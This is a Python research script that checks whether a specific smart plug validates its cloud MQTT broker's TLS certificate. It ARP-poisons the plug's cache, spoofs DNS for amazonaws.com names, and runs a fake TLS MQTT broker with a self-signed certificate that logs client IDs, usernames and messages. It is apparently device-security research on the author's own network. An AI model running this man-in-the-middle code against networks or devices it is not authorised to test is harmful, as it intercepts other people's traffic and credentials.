"""Phase 1d: does the H5086 validate its MQTT broker's TLS certificate?

Method (no internet forwarding; the plug is offline from the cloud during the test):
  1. ARP-poison ONLY the plug's entries for the gateway and the LAN DNS server,
     so its DNS queries arrive at this PC.
  2. Answer DNS queries for *.amazonaws.com with this PC's IP (TTL 30 s).
     Every other name is resolved for real and answered truthfully (and logged).
  3. Run a TLS server on :8883 with a self-signed cert for
     *.iot.us-east-1.amazonaws.com and a minimal MQTT 3.1.1 responder.

Outcomes logged to research/data/captures/tls-trust-<stamp>.log:
  - TLS alert "unknown ca"/"bad certificate" -> plug validates certs (local broker impossible
    without firmware keys)
  - MQTT CONNECT received -> plug does NOT validate: full local control is possible.

Run elevated, then power-cycle the plug when prompted so it re-resolves DNS:
    .venv\\Scripts\\python research\\wifi\\tls_trust_test.py --minutes 4
After the test ARP is restored; power-cycle the plug again so it reconnects to the cloud.
"""

from __future__ import annotations

import argparse
import datetime as dt
import ipaddress
import pathlib
import socket
import ssl
import subprocess
import threading
import time

from cryptography import x509
from cryptography.hazmat.primitives import hashes, serialization
from cryptography.hazmat.primitives.asymmetric import rsa
from cryptography.x509.oid import NameOID
from scapy.all import (  # type: ignore[import-untyped]
    ARP,
    DNS,
    DNSQR,
    DNSRR,
    IP,
    UDP,
    Ether,
    PcapNgWriter,
    conf,
    get_if_hwaddr,
    getmacbyip,
    sendp,
    sniff,
)

PLUG_IP = "192.168.0.202"
PLUG_MAC = "d0:c9:07:a2:93:c0"
GATEWAY_IP = "192.168.0.1"
SPOOF_SUFFIX = ".amazonaws.com."
FW_RULE = "govee-tls-trust-test"


def make_cert(out_dir: pathlib.Path) -> tuple[str, str]:
    key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
    name = x509.Name([x509.NameAttribute(NameOID.COMMON_NAME, "*.iot.us-east-1.amazonaws.com")])
    now = dt.datetime.now(dt.timezone.utc)
    cert = (
        x509.CertificateBuilder()
        .subject_name(name)
        .issuer_name(name)
        .public_key(key.public_key())
        .serial_number(x509.random_serial_number())
        .not_valid_before(now - dt.timedelta(days=1))
        .not_valid_after(now + dt.timedelta(days=30))
        .add_extension(
            x509.SubjectAlternativeName(
                [x509.DNSName("*.iot.us-east-1.amazonaws.com"), x509.DNSName("*.amazonaws.com")]
            ),
            critical=False,
        )
        .sign(key, hashes.SHA256())
    )
    cert_p, key_p = out_dir / "fake-broker.crt", out_dir / "fake-broker.key"
    cert_p.write_bytes(cert.public_bytes(serialization.Encoding.PEM))
    key_p.write_bytes(
        key.private_bytes(serialization.Encoding.PEM, serialization.PrivateFormat.PKCS8, serialization.NoEncryption())
    )
    return str(cert_p), str(key_p)


def read_varlen(buf: bytes, i: int) -> tuple[int, int]:
    mult, val = 1, 0
    while True:
        b = buf[i]
        i += 1
        val += (b & 0x7F) * mult
        if not b & 0x80:
            return val, i
        mult *= 128


def mqtt_str(buf: bytes, i: int) -> tuple[str, int]:
    n = int.from_bytes(buf[i : i + 2], "big")
    return buf[i + 2 : i + 2 + n].decode(errors="replace"), i + 2 + n


def main() -> None:
    ap = argparse.ArgumentParser()
    ap.add_argument("--minutes", type=float, default=4)
    ap.add_argument("--dns-ip", default="192.168.0.110", help="LAN DNS server the plug uses")
    ap.add_argument("--out", default="research/data/captures")
    args = ap.parse_args()

    conf.verb = 0
    iface, my_ip, _ = conf.route.route(PLUG_IP)
    if "loopback" in str(iface).lower():
        raise SystemExit("Npcap driver stopped: run  sc.exe start npcap  (elevated)")
    my_mac = get_if_hwaddr(iface)
    spoof_ips = [GATEWAY_IP] + ([args.dns_ip] if args.dns_ip else [])
    real_macs = {ip: getmacbyip(ip) for ip in spoof_ips}
    for ip, mac in real_macs.items():
        if not mac or mac == "ff:ff:ff:ff:ff:ff":
            raise SystemExit(f"cannot resolve MAC for {ip}")

    out_dir = pathlib.Path(args.out)
    out_dir.mkdir(parents=True, exist_ok=True)
    stamp = dt.datetime.now().strftime("%Y%m%d-%H%M%S")
    log_f = (out_dir / f"tls-trust-{stamp}.log").open("w", encoding="utf-8")
    pcap = PcapNgWriter(str(out_dir / f"tls-trust-{stamp}.pcapng"))
    lock = threading.Lock()
    stop = threading.Event()

    def log(msg: str) -> None:
        line = f"{dt.datetime.now().isoformat(timespec='milliseconds')}  {msg}"
        print(line, flush=True)
        with lock:
            log_f.write(line + "\n")
            log_f.flush()

    log(f"iface={iface} me={my_mac}/{my_ip} spoofing plug's view of {real_macs}")
    cert_p, key_p = make_cert(out_dir)

    # ---- ARP: poison only the plug's cache --------------------------------
    def poison() -> None:
        pkts = [
            Ether(dst=PLUG_MAC) / ARP(op=2, pdst=PLUG_IP, hwdst=PLUG_MAC, psrc=ip, hwsrc=my_mac) for ip in spoof_ips
        ]
        while not stop.is_set():
            sendp(pkts, iface=iface)
            stop.wait(1)

    def restore() -> None:
        pkts = [
            Ether(dst=PLUG_MAC) / ARP(op=2, pdst=PLUG_IP, hwdst=PLUG_MAC, psrc=ip, hwsrc=mac)
            for ip, mac in real_macs.items()
        ]
        for _ in range(5):
            sendp(pkts, iface=iface)
            time.sleep(0.5)

    # ---- DNS responder ------------------------------------------------------
    def on_pkt(pkt) -> None:  # noqa: ANN001
        with lock:
            pcap.write(pkt)
        if not (pkt.haslayer(DNS) and pkt.haslayer(UDP) and pkt[UDP].dport == 53 and pkt[DNS].qr == 0):
            return
        if pkt[Ether].src.lower() != PLUG_MAC or not pkt.haslayer(DNSQR):
            return
        qname = pkt[DNSQR].qname.decode(errors="replace")
        qtype = pkt[DNSQR].qtype
        if qtype == 1 and qname.lower().endswith(SPOOF_SUFFIX):
            answer, note = my_ip, "SPOOFED"
        else:
            try:
                answer = socket.gethostbyname(qname.rstrip(".")) if qtype == 1 else None
            except OSError:
                answer = None
            note = "real"
        log(f"DNS query from plug: {qname} type={qtype} -> {answer} ({note}) server={pkt[IP].dst}")
        resp = (
            Ether(src=my_mac, dst=PLUG_MAC)
            / IP(src=pkt[IP].dst, dst=PLUG_IP)
            / UDP(sport=53, dport=pkt[UDP].sport)
            / DNS(
                id=pkt[DNS].id,
                qr=1,
                aa=0,
                rd=1,
                ra=1,
                qd=pkt[DNS].qd,
                an=DNSRR(rrname=qname, type="A", ttl=30, rdata=answer) if answer else None,
                rcode=0 if answer or qtype != 1 else 3,
            )
        )
        sendp(resp, iface=iface)

    # ---- Fake TLS MQTT broker ----------------------------------------------
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    ctx.minimum_version = ssl.TLSVersion.TLSv1
    ctx.set_ciphers("ALL:@SECLEVEL=0")
    ctx.load_cert_chain(cert_p, key_p)
    ctx.verify_mode = ssl.CERT_NONE

    def handle_client(raw: socket.socket, addr) -> None:  # noqa: ANN001
        log(f"TCP connect from {addr} -> attempting TLS handshake")
        raw.settimeout(15)
        try:
            tls = ctx.wrap_socket(raw, server_side=True)
        except ssl.SSLError as e:
            log(f"RESULT: TLS handshake FAILED: {e.reason or e}  -> plug likely VALIDATES the cert")
            raw.close()
            return
        except OSError as e:
            log(f"TLS handshake socket error: {e!r} (plug may have aborted after seeing our cert)")
            raw.close()
            return
        log(f"RESULT: TLS handshake SUCCEEDED ({tls.version()}, {tls.cipher()}) -> plug does NOT validate!")
        buf = b""
        try:
            while not stop.is_set():
                chunk = tls.recv(4096)
                if not chunk:
                    log("plug closed connection")
                    break
                buf += chunk
                while len(buf) >= 2:
                    rem, i = read_varlen(buf, 1)
                    if len(buf) < i + rem:
                        break
                    hdr, body, buf = buf[0], buf[i : i + rem], buf[i + rem :]
                    ptype = hdr >> 4
                    if ptype == 1:  # CONNECT
                        j = 0
                        proto, j = mqtt_str(body, j)
                        level, flags = body[j], body[j + 1]
                        j += 4
                        cid, j = mqtt_str(body, j)
                        extra = ""
                        if flags & 0x04:
                            wt, j = mqtt_str(body, j)
                            wm, j = mqtt_str(body, j)
                            extra += f" will={wt}:{wm}"
                        if flags & 0x80:
                            user, j = mqtt_str(body, j)
                            extra += f" user={user}"
                        if flags & 0x40:
                            extra += " password=<present>"
                        log(f"MQTT CONNECT proto={proto} level={level} flags={flags:#04x} client_id={cid}{extra}")
                        tls.sendall(b"\x20\x02\x00\x00")
                    elif ptype == 8:  # SUBSCRIBE
                        pid = body[:2]
                        j, topics = 2, []
                        while j < len(body):
                            t, j = mqtt_str(body, j)
                            topics.append((t, body[j]))
                            j += 1
                        log(f"MQTT SUBSCRIBE {topics}")
                        tls.sendall(b"\x90" + bytes([2 + len(topics)]) + pid + bytes(q for _, q in topics))
                    elif ptype == 3:  # PUBLISH
                        topic, j = mqtt_str(body, 0)
                        qos = (hdr >> 1) & 3
                        if qos:
                            pid, j = body[j : j + 2], j + 2
                            tls.sendall(b"\x40\x02" + pid)
                        log(f"MQTT PUBLISH topic={topic} payload={body[j:]!r}")
                    elif ptype == 12:  # PINGREQ
                        tls.sendall(b"\xd0\x00")
                        log("MQTT PINGREQ")
                    else:
                        log(f"MQTT packet type={ptype} body={body!r}")
        except (OSError, ssl.SSLError) as e:
            log(f"connection ended: {e!r}")
        finally:
            tls.close()

    def broker() -> None:
        srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        srv.bind(("0.0.0.0", 8883))
        srv.listen(5)
        srv.settimeout(1)
        while not stop.is_set():
            try:
                c, a = srv.accept()
            except TimeoutError:
                continue
            threading.Thread(target=handle_client, args=(c, a), daemon=True).start()
        srv.close()

    subprocess.run(
        ["netsh", "advfirewall", "firewall", "add", "rule", f"name={FW_RULE}", "dir=in", "action=allow",
         "protocol=TCP", "localport=8883", f"remoteip={PLUG_IP}"],
        capture_output=True, check=False,
    )
    bpf = f"ether src {PLUG_MAC} or ether dst {PLUG_MAC}"
    threads = [
        threading.Thread(target=broker, daemon=True),
        threading.Thread(
            target=lambda: sniff(iface=iface, filter=bpf, prn=on_pkt, store=False, stop_filter=lambda _: stop.is_set()),
            daemon=True,
        ),
    ]
    try:
        for t in threads:
            t.start()
        time.sleep(1)
        threading.Thread(target=poison, daemon=True).start()
        log(">>> NOW: unplug the smart plug, wait 5 s, plug it back in. Watching for DNS + TLS...")
        end = time.monotonic() + args.minutes * 60
        while time.monotonic() < end:
            time.sleep(0.5)
    except KeyboardInterrupt:
        log("interrupted")
    finally:
        stop.set()
        restore()
        subprocess.run(["netsh", "advfirewall", "firewall", "delete", "rule", f"name={FW_RULE}"],
                       capture_output=True, check=False)
        with lock:
            pcap.close()
        log(">>> Done. ARP restored, firewall rule removed. Power-cycle the plug so it reconnects to the cloud.")
        log_f.close()


if __name__ == "__main__":
    main()
